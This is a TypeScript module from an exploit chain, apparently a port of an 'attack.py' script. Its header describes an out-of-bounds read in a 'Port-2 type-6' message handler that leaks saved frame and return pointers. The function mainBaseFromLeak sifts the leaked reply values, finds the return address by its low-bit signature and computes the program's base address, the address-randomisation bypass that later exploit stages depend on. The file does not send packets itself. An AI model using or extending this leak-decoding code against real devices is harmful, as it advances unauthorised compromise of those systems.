/**
 * Bug 1: the Port-2 type-6 base leak.
 *
 * A forged type-6 session message makes the handler store up to 255 member
 * entries from a fixed 4-element array, so a count past 11 discloses the
 * dispatcher's saved x29/x30 as "member ids"; a following type-3 echoes them
 * back as type-9 replies. This module only classifies the replies once they
 * are already decoded ids -- it never builds or sends a packet.
 */

import {
  MAIN_BASE_MAX,
  MAIN_BASE_MIN,
  MAIN_BROADCAST_RETURN,
  MAIN_LOOPBACK_HP,
  MAIN_LOOPBACK_WS,
  MAIN_UNICAST_RETURN,
} from '../violet/index.ts';

const U64_MASK = (1n << 64n) - 1n;
const USER_VA_MAX = 0x0001_0000_0000_0000n;

/** One type-9 reply: `key`/`tag` are the echoed selector and companion byte,
 * `id` is the disclosed 64-bit value (a stale saved register, a stack
 * address, a heap pointer, or ordinary small scalar junk). */
export interface Type9Entry {
  readonly key: number;
  readonly tag: number;
  readonly id: bigint;
}

export type ReturnLoop = 'unicast' | 'broadcast';

export interface LeakResult {
  readonly ok: boolean;
  readonly mainBase: bigint | null;
  readonly x29: bigint | null;
  readonly x30: bigint | null;
  readonly loop: ReturnLoop | null;
  readonly failedGate: 'loop' | 'frame pointer' | 'base' | null;
}

function isUserPointer(value: bigint): boolean {
  return value >= 0x1000n && value < USER_VA_MAX;
}

function isStackCandidate(value: bigint, mainBase: bigint): boolean {
  if (!isUserPointer(value)) return false;
  if (value & 0xfn) return false;
  if (mainBase <= value && value < mainBase + 0x4000_0000n) return false;
  return true;
}

/**
 * Applies the leak's gates to echoed type-9 entries: find the dispatcher's
 * saved x30 (by its known low-12-bit return-site signature), subtract the
 * matching loop's offset to get `main_base`, then confirm a plausible saved
 * x29 (a stack address) and that `main_base` is page-aligned and in the
 * expected module-base range. Entries tagged `0xfd` are never stored by the
 * console so they carry no
 * information and are ignored.
 */
export function mainBaseFromLeak(entries: readonly Type9Entry[]): LeakResult {
  // Mirrors attack.py's `main_base_from_leak` exactly, including its one
  // surprise: `result` is a single object mutated across every candidate
  // group, so a later group's partial progress (x30/loop/main_base, or x29)
  // overwrites an earlier group's, even when that later group ultimately
  // fails its own gate. Match that, not a "cleaner" per-group reset, so a
  // caller inspecting a failed result sees exactly what the Python oracle
  // would report.
  let ok = false;
  let mainBase: bigint | null = null;
  let x29: bigint | null = null;
  let x30: bigint | null = null;
  let loop: ReturnLoop | null = null;
  let failedGate: LeakResult['failedGate'] = 'loop';

  if (entries.length === 0) return { ok, mainBase, x29, x30, loop, failedGate };

  const usable = entries.filter((e) => e.tag !== 0xfd);
  if (usable.length === 0) return { ok, mainBase, x29, x30, loop, failedGate };

  const groups = new Map<number, Type9Entry[]>();
  for (const entry of usable) {
    const group = groups.get(entry.key);
    if (group) group.push(entry);
    else groups.set(entry.key, [entry]);
  }

  const loopbackLow12 = new Set([
    MAIN_LOOPBACK_HP & 0xfff,
    MAIN_LOOPBACK_WS & 0xfff,
  ]);
  const unicastLow12 = MAIN_UNICAST_RETURN & 0xfff;
  const broadcastLow12 = MAIN_BROADCAST_RETURN & 0xfff;

  let bestFailure: LeakResult['failedGate'] = 'loop';
  for (const group of groups.values()) {
    let x30Entry: Type9Entry | null = null;
    let groupLoop: ReturnLoop | null = null;
    for (const entry of group) {
      const low = Number(entry.id & 0xfffn);
      if (loopbackLow12.has(low)) continue;
      if (low === unicastLow12) {
        x30Entry = entry;
        groupLoop = 'unicast';
        break;
      }
      if (low === broadcastLow12) {
        x30Entry = entry;
        groupLoop = 'broadcast';
        break;
      }
    }
    if (x30Entry === null || groupLoop === null) continue;

    x30 = x30Entry.id;
    loop = groupLoop;
    const offset = groupLoop === 'unicast' ? BigInt(MAIN_UNICAST_RETURN) : BigInt(MAIN_BROADCAST_RETURN);
    const base = (x30Entry.id - offset) & U64_MASK;
    mainBase = base;

    const x29Entry = group.find((e) => (e.id & 0xfffn) === 0xf0n && isStackCandidate(e.id, base));
    if (!x29Entry) {
      failedGate = 'frame pointer';
      bestFailure = 'frame pointer';
      continue;
    }
    x29 = x29Entry.id;

    if (base % 0x1000n !== 0n || base < BigInt(MAIN_BASE_MIN) || base >= BigInt(MAIN_BASE_MAX)) {
      failedGate = 'base';
      bestFailure = 'base';
      continue;
    }

    return { ok: true, mainBase, x29, x30, loop, failedGate: null };
  }

  return { ok: false, mainBase, x29, x30, loop, failedGate: bestFailure };
}
